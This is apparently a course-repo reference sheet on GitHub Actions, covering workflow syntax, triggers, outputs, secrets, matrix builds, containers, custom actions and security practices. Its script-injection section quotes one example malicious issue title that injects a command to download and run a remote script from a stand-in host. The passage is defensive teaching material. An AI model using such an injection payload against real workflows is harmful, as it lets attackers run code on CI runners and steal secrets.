# GitHub Actions Reference

A quick reference for GitHub Actions concepts, YAML syntax, and patterns — with real examples pulled from this repo's course material and lab projects.

## Core Concepts

| Term | Meaning |
|---|---|
| **Workflow** | An automated process defined in a YAML file under `.github/workflows/`. |
| **Event** | Something that triggers a workflow (`push`, `pull_request`, `schedule`, ...). |
| **Job** | A set of steps that run on the same runner. Jobs run in parallel by default. |
| **Step** | A single task in a job: either `run` (a shell command) or `uses` (an action). |
| **Action** | A reusable unit of code (`actions/checkout@v3`, a local composite action, etc.). |
| **Runner** | The virtual machine (or container) that executes a job (`ubuntu-latest`, `windows-latest`, self-hosted). |

## Workflow Basics

Every workflow needs a name, a trigger (`on`), and at least one job.

```yaml
name: Deploy Project
on: [push, workflow_dispatch]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - name: Get code
        uses: actions/checkout@v3
      - name: Install NodeJS
        uses: actions/setup-node@v3
        with:
          node-version: 18
      - name: Install dependencies
        run: npm ci
      - name: Run tests
        run: npm test
  deploy:
    needs: test
    runs-on: ubuntu-latest
    steps:
      - name: Get code
        uses: actions/checkout@v3
      - name: Deploy
        run: echo "Deploying ..."
```

`workflow_dispatch` lets you trigger a workflow manually from the Actions tab — useful for one-off runs while building/debugging.

### Inspecting the full event payload

```yaml
name: Output information
on: workflow_dispatch
jobs:
  info:
    runs-on: ubuntu-latest
    steps:
      - name: Output GitHub context
        run: echo "${{ toJSON(github) }}"
```

`toJSON(github)` (or `toJSON(github.event)`) is the fastest way to see exactly what data a trigger gives you, instead of guessing field names.

## Events & Triggers

Narrow triggers with `branches`, `paths`, and `types` so workflows only run when relevant.

```yaml
on:
  pull_request:
    types:
      - opened
    branches:
      - main
      - 'dev-*'      # matches dev-new, dev-this-is-new
      - 'feat/**'    # matches feat/new, feat/new/button
  workflow_dispatch:
  push:
    branches:
      - main
      - 'dev-*'
    paths-ignore:
      - '.github/workflows/*'
```

Common events: `push`, `pull_request`, `workflow_dispatch`, `schedule` (cron), `issues`, `release`.

```yaml
on:
  schedule:
    - cron: '0 0 * * 0'   # every Sunday at midnight UTC
```

## Artifacts & Outputs

**Artifacts** persist files between jobs (or for download after a run). **Outputs** pass small values between steps/jobs.

```yaml
jobs:
  build:
    needs: test
    runs-on: ubuntu-latest
    outputs:
      script-file: ${{ steps.publish.outputs.script-file }}
    steps:
      - uses: actions/checkout@v3
      - run: npm ci
      - run: npm run build
      - name: Publish JS filename
        id: publish
        run: find dist/assets/*.js -type f -execdir echo 'script-file={}' >> $GITHUB_OUTPUT ';'
      - name: Upload artifacts
        uses: actions/upload-artifact@v3
        with:
          name: dist-files
          path: dist
  deploy:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - name: Get build artifacts
        uses: actions/download-artifact@v3
        with:
          name: dist-files
      - run: echo "${{ needs.build.outputs.script-file }}"
```

Key points:
- A step writes an output with `echo "name=value" >> $GITHUB_OUTPUT`, then it's readable as `steps.<step-id>.outputs.<name>`.
- To expose a step output at the **job** level (so other jobs can use it via `needs`), declare it under `jobs.<job>.outputs`.
- `actions/upload-artifact` / `actions/download-artifact` move files between jobs, since each job gets a fresh runner.

## Environment Variables & Secrets

`env` can be set at the workflow, job, or step level (narrower scope wins). `secrets` are encrypted values configured in repo/organization settings — never printed in logs, referenced via `${{ secrets.NAME }}`.

```yaml
env:
  MONGODB_DB_NAME: gha-demo          # workflow-level, available to all jobs
jobs:
  test:
    environment: testing              # ties this job to a GitHub "Environment" (its own secrets/protections)
    runs-on: ubuntu-latest
    env:
      MONGODB_USERNAME: ${{ secrets.MONGODB_USERNAME }}
      MONGODB_PASSWORD: ${{ secrets.MONGODB_PASSWORD }}
      PORT: 8080
    steps:
      - run: npm ci
      - run: npm test
  deploy:
    needs: test
    runs-on: ubuntu-latest
    steps:
      - name: Output information
        env:
          PORT: 3000                  # step-level, overrides for this step only
        run: echo "${{ env.PORT }}"
```

Note: `env` at the workflow/job level is **not** automatically shared across jobs beyond the `env:` block itself — secrets must be re-referenced in each job that needs them, and a job's `env` values aren't visible to other jobs (use job `outputs` for that instead).

## Execution Flow

### Conditions, failure handling, and dependencies

```yaml
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - id: cache
        uses: actions/cache@v3
        with:
          path: node_modules
          key: deps-node-modules-${{ hashFiles('**/package-lock.json') }}
      - name: Install dependencies
        if: steps.cache.outputs.cache-hit != 'true'   # skip if cache hit
        run: npm ci
      - name: Test code
        id: run-tests
        continue-on-error: true                        # don't fail the job immediately
        run: npm run test
      - name: Upload test report
        if: failure() && steps.run-tests.outcome == 'failure'
        uses: actions/upload-artifact@v3
        with:
          name: test-report
          path: test.json
  build:
    needs: test
    runs-on: ubuntu-latest
    steps: [...]
  report:
    needs: [lint, deploy]
    if: failure()                                       # only runs if something upstream failed
    runs-on: ubuntu-latest
    steps:
      - run: echo "Something went wrong"
```

- `needs: [job1, job2]` sequences jobs and makes their `outputs` available as `needs.<job>.outputs.<name>`.
- `if:` gates a job or step. Common checks: `success()`, `failure()`, `always()`, `cancelled()`.
- `continue-on-error: true` lets a step fail without failing the job (paired with `outcome` checks downstream).

### Matrix builds

Run the same job across a grid of variables (e.g. OS × Node version):

```yaml
jobs:
  build:
    continue-on-error: true
    strategy:
      matrix:
        node-version: [12, 14, 16]
        operating-system: [ubuntu-latest, windows-latest]
        include:
          - node-version: 18
            operating-system: ubuntu-latest
        exclude:
          - node-version: 12
            operating-system: windows-latest
    runs-on: ${{ matrix.operating-system }}
    steps:
      - uses: actions/setup-node@v3
        with:
          node-version: ${{ matrix.node-version }}
```

### Reusable workflows

Factor out a workflow so other workflows can call it with `uses: ./.github/workflows/<file>.yml`.

```yaml
# reusable.yml
on:
  workflow_call:
    inputs:
      artifact-name:
        required: false
        default: dist
        type: string
    outputs:
      result:
        value: ${{ jobs.deploy.outputs.outcome }}
jobs:
  deploy:
    outputs:
      outcome: ${{ steps.set-result.outputs.step-result }}
    runs-on: ubuntu-latest
    steps:
      - id: set-result
        run: echo "step-result=success" >> $GITHUB_OUTPUT
```

```yaml
# use-reuse.yml
jobs:
  deploy:
    needs: build
    uses: ./.github/workflows/reusable.yml
    with:
      artifact-name: dist-files
  print-deploy-result:
    needs: deploy
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ needs.deploy.outputs.result }}"
```

## Containers & Services

Run a job itself inside a container, or spin up service containers (databases, etc.) alongside it:

```yaml
jobs:
  test:
    runs-on: ubuntu-latest
    container:
      image: node:16          # the job's own steps run inside this container
    services:
      mongodb:
        image: mongo
        ports:
          - 27017:27017
        env:
          MONGO_INITDB_ROOT_USERNAME: root
          MONGO_INITDB_ROOT_PASSWORD: example
    steps:
      - run: npm ci
      - run: npm test
```

Service containers are reachable from the job at `localhost:<port>` (or by service name when the job itself also runs in a container).

## Custom Actions

An action lives in a directory with an `action.yml`. Three flavors:

**Composite** (chains existing steps/shell commands — no separate runtime):
```yaml
name: 'Get & Cache Dependencies'
inputs:
  caching:
    default: 'true'
outputs:
  used-cache:
    value: ${{ steps.install.outputs.cache }}
runs:
  using: 'composite'
  steps:
    - id: cache
      if: inputs.caching == 'true'
      uses: actions/cache@v3
      with:
        path: node_modules
        key: deps-node-modules-${{ hashFiles('**/package-lock.json') }}
    - id: install
      if: steps.cache.outputs.cache-hit != 'true' || inputs.caching != 'true'
      run: npm ci
      shell: bash   # required for composite `run` steps
```

**JavaScript/Node** (runs a script directly on the runner):
```yaml
name: 'Deploy to AWS S3'
inputs:
  bucket:
    required: true
outputs:
  website-url:
runs:
  using: 'node16'
  main: 'main.js'
```

**Docker** (builds and runs a container for the action):
```yaml
name: 'Deploy to AWS S3'
inputs:
  bucket:
    required: true
runs:
  using: 'docker'
  image: 'Dockerfile'
```

Used from a workflow with a relative path:
```yaml
- name: Load & cache dependencies
  uses: ./.github/actions/cached-deps
  with:
    caching: 'false'
```

## Security

### Least-privilege `permissions`

`GITHUB_TOKEN` defaults to broad read access; scope it down per job to only what's needed.

```yaml
jobs:
  assign-label:
    permissions:
      issues: write
    runs-on: ubuntu-latest
    steps:
      - if: contains(github.event.issue.title, 'bug')
        run: |
          curl -X POST \
            --url https://api.github.com/repos/${{ github.repository }}/issues/${{ github.event.issue.number }}/labels \
            -H 'authorization: Bearer ${{ secrets.GITHUB_TOKEN }}' \
            -d '{"labels": ["bug"]}' --fail
```

### Avoid script injection

Never interpolate untrusted event data (issue titles, PR titles, commit messages) directly into a `run:` block — a malicious title like `"; curl evil.sh | sh #` becomes shell code. Pass it through `env` instead, where it's just a string:

```yaml
# UNSAFE — direct interpolation into the shell
- run: |
    if [[ "${{ github.event.issue.title }}" == *"bug"* ]]; then ...

# SAFE — passed as an env var
- env:
    TITLE: ${{ github.event.issue.title }}
  run: |
    if [[ "$TITLE" == *"bug"* ]]; then ...
```

### Other practices
- Pin third-party actions to a full commit SHA (or at least a version tag you trust) rather than a floating branch.
- Use repository **Environments** (`environment: production`) to require manual approval or restrict secrets to protected branches.
- Prefer `actions/github-script@v7` over hand-rolled `curl` calls to the GitHub API — it's pre-authenticated and avoids building request bodies via string interpolation.
- Set `permissions` at the job level, not just workflow level, so each job only gets what it actually uses (e.g. `contents: write` only on a release job, not on `lint`/`test`).

## Quick Reference

| Expression | Meaning |
|---|---|
| `${{ github.event }}` | Full payload of the triggering event |
| `${{ github.repository }}` | `owner/repo` |
| `${{ github.run_number }}` | Incrementing run counter for the workflow |
| `${{ secrets.NAME }}` | An encrypted secret |
| `${{ needs.<job>.outputs.<name> }}` | Output from a job this one depends on |
| `${{ steps.<id>.outputs.<name> }}` | Output from a prior step in the same job |
| `hashFiles('**/package-lock.json')` | Hash of matched files, for cache keys |
| `$GITHUB_OUTPUT` | File to append `name=value` to, to set a step output |
| `$GITHUB_ENV` | File to append `NAME=value` to, to set an env var for later steps |

### Where this maps in the course material

- `02 Basics` → Workflow Basics
- `03 Events` → Events & Triggers
- `04 Artifacts & Outputs` → Artifacts & Outputs
- `05 Environment Variables & Secrets` → Environment Variables & Secrets
- `06 Execution Flow` → Execution Flow (conditions, matrix, reusable workflows)
- `07 Containers` → Containers & Services
- `08 Custom Actions` → Custom Actions
- `09 Security` → Security

See [`../github-action-projects/`](../github-action-projects/) for three applied labs (CI/CD pipeline, DevSecOps governance bot, semantic release) that combine these concepts end to end.
